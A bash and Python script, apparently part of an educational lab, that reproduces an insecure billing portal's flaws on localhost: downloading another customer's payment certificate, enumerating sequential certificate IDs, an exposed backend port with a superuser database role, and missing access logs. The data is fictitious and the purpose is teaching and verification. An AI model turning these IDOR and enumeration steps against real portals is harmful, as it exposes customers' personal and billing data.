#!/usr/bin/env bash
# main（脆弱性のある構成）で、公表された構造を教材として再現する。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23380}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23381}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-billing-cert-lab"

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-billing-cert-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_billing -t -A -c "SELECT count(*) FROM certificate_access_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read certificate_access_logs (got: ${pre_logs})" >&2
  exit 1
fi

echo "=== [1] Layer 1: logged-in customer downloads another customer's payment certificate ==="
BASE_URL="$BASE_URL" python3 - <<'PY'
import os, sys, urllib.request, urllib.error

base = os.environ["BASE_URL"]

def get(path, token):
    req = urllib.request.Request(base + path, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

# 佐藤 花子（顧客2）のセッションで、山田 太郎（顧客1）の証明書 10001 を取得する
st, body = get("/api/certificates/10001/download", "sess_demo_sato")
if st != 200:
    sys.exit("FAIL: expected 200 for another customer's certificate on vulnerable main, got %s" % st)
for marker in ("山田 太郎", "東京都サンプル区架空町1-1-1", "090-0000-0011", "データ利用量", "利用料金合計"):
    if marker not in body:
        sys.exit("FAIL: expected marker %r in the certificate body" % marker)
print("REPRODUCED [1]: customer 2 downloaded customer 1's certificate 10001 (name, address, phone, usage, fee).")
PY

echo "=== [2] Layer 2: a program enumerates sequential certificate numbers without being stopped ==="
BASE_URL="$BASE_URL" python3 - <<'PY'
import os, sys, urllib.request, urllib.error

base = os.environ["BASE_URL"]

def get(path, token):
    req = urllib.request.Request(base + path, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

names = set()
for cert_id in range(10001, 10013):
    st, body = get("/api/certificates/%d/download" % cert_id, "sess_demo_suzuki")
    if st != 200:
        sys.exit("FAIL: expected 200 for certificate %d during enumeration on vulnerable main, got %s" % (cert_id, st))
    for n in ("山田 太郎", "佐藤 花子", "鈴木 一郎", "田中 美咲"):
        if ("氏名: " + n) in body:
            names.add(n)
if len(names) != 4:
    sys.exit("FAIL: expected certificates of all 4 customers, got %s" % sorted(names))
print("REPRODUCED [2]: 12 sequential requests by one session returned 200 and exposed all 4 customers' certificates.")
PY

echo "=== [3] Layer 3: direct backend port and superuser DB role ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-billing-cert-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve ${SERVICE_ID}" >&2
  exit 1
fi
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected portal_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
secret="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT secret_value FROM portal_staff_secrets LIMIT 1").fetchone()[0])')"
if [[ "$secret" != "demo_staff_note_not_real" ]]; then
  echo "FAIL: expected the app role to read portal_staff_secrets on vulnerable main" >&2
  exit 1
fi
echo "REPRODUCED [3]: direct port ${DIRECT_PORT} is open, DB role is SUPERUSER and can read portal_staff_secrets."

echo "=== [4] Layer 4: certificate downloads leave no access record ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_billing -t -A -c "SELECT count(*) FROM certificate_access_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new access records on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: 13 certificate downloads above added 0 rows to certificate_access_logs."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
